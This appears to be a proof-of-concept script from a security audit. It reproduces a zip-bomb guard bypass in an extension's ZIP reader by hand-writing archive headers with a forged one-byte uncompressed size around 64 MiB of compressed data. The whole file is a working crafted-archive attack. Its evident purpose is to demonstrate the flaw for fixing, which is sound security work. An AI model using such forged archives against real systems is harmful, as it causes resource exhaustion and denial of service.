/**
 * Reproduces the zip-bomb guard bypass in krcZipMountService.ts.
 *
 * Creates a 64 MiB payload, compresses it, then writes a central directory
 * with a forged uncompressedSize of 1 byte. The mount guard trusts that field,
 * so it does not skip the entry; getData() inflates the real 64 MiB.
 */
const fs = require("fs");
const os = require("os");
const path = require("path");
const zlib = require("zlib");

const root = path.resolve(__dirname, "../../..");
const esbuild = require(path.join(root, "extension/node_modules/esbuild"));
const outDir = path.join(os.tmpdir(), "krl-audit-poc");
fs.mkdirSync(outDir, { recursive: true });

esbuild.buildSync({
  entryPoints: [path.join(root, "extension/client/src/lib/simpleZip.ts")],
  bundle: true,
  outfile: path.join(outDir, "simpleZip.js"),
  format: "cjs",
  platform: "node",
  target: "node18",
  logLevel: "silent",
});

const { SimpleZipReader } = require(path.join(outDir, "simpleZip.js"));

const name = Buffer.from("payload.bin");
const real = Buffer.alloc(64 * 1024 * 1024, 0x41);
const compressed = zlib.deflateRawSync(real, { level: 9 });

const local = Buffer.alloc(30 + name.length);
local.writeUInt32LE(0x04034b50, 0);
local.writeUInt16LE(20, 4);
local.writeUInt16LE(0, 6);
local.writeUInt16LE(8, 8);
local.writeUInt32LE(0, 10);
local.writeUInt32LE(0, 12);
local.writeUInt32LE(0, 14);
local.writeUInt32LE(compressed.length, 18);
local.writeUInt32LE(1, 22); // forged uncompressed size
local.writeUInt16LE(name.length, 26);
local.writeUInt16LE(0, 28);
name.copy(local, 30);

const central = Buffer.alloc(46 + name.length);
central.writeUInt32LE(0x02014b50, 0);
central.writeUInt16LE(20, 4);
central.writeUInt16LE(20, 6);
central.writeUInt16LE(0, 8);
central.writeUInt16LE(8, 10);
central.writeUInt32LE(0, 12);
central.writeUInt32LE(0, 14);
central.writeUInt32LE(0, 16);
central.writeUInt32LE(compressed.length, 20);
central.writeUInt32LE(1, 24); // forged uncompressed size
central.writeUInt16LE(name.length, 28);
central.writeUInt16LE(0, 30);
central.writeUInt16LE(0, 32);
central.writeUInt16LE(0, 34);
central.writeUInt16LE(0, 36);
central.writeUInt32LE(0, 38);
central.writeUInt32LE(0, 42);
name.copy(central, 46);

const cdOffset = local.length + compressed.length;
const eocd = Buffer.alloc(22);
eocd.writeUInt32LE(0x06054b50, 0);
eocd.writeUInt16LE(1, 8);
eocd.writeUInt16LE(1, 10);
eocd.writeUInt32LE(central.length, 12);
eocd.writeUInt32LE(cdOffset, 16);

const zipPath = path.join(outDir, "bomb.zip");
fs.writeFileSync(zipPath, Buffer.concat([local, compressed, central, eocd]));

const reader = new SimpleZipReader(zipPath);
const entry = reader.getEntries()[0];
const declared = entry.uncompressedSize;

const isAbnormalRatio =
  entry.compressedSize > 0 &&
  entry.uncompressedSize / entry.compressedSize > 250 &&
  entry.uncompressedSize > 1024 * 1024 * 1024;
const exceedsNodeBufferLimit = entry.uncompressedSize > 2 * 1024 * 1024 * 1024;
const guardWouldSkip = isAbnormalRatio || exceedsNodeBufferLimit;
let actual = -1;
let extractionError = "";
try {
  actual = entry.getData().length;
} catch (error) {
  extractionError = error instanceof Error ? error.message : String(error);
}

console.log(`zip bytes: ${fs.statSync(zipPath).size}`);
console.log(`declared uncompressedSize: ${declared}`);
console.log(`compressedSize: ${entry.compressedSize}`);
console.log(`mount guard would skip: ${guardWouldSkip}`);
console.log(`actual inflated bytes: ${actual}`);
if (extractionError) {
  console.log(`extraction rejected: ${extractionError}`);
}
console.log(`guard bypassed: ${actual > declared * 1000}`);

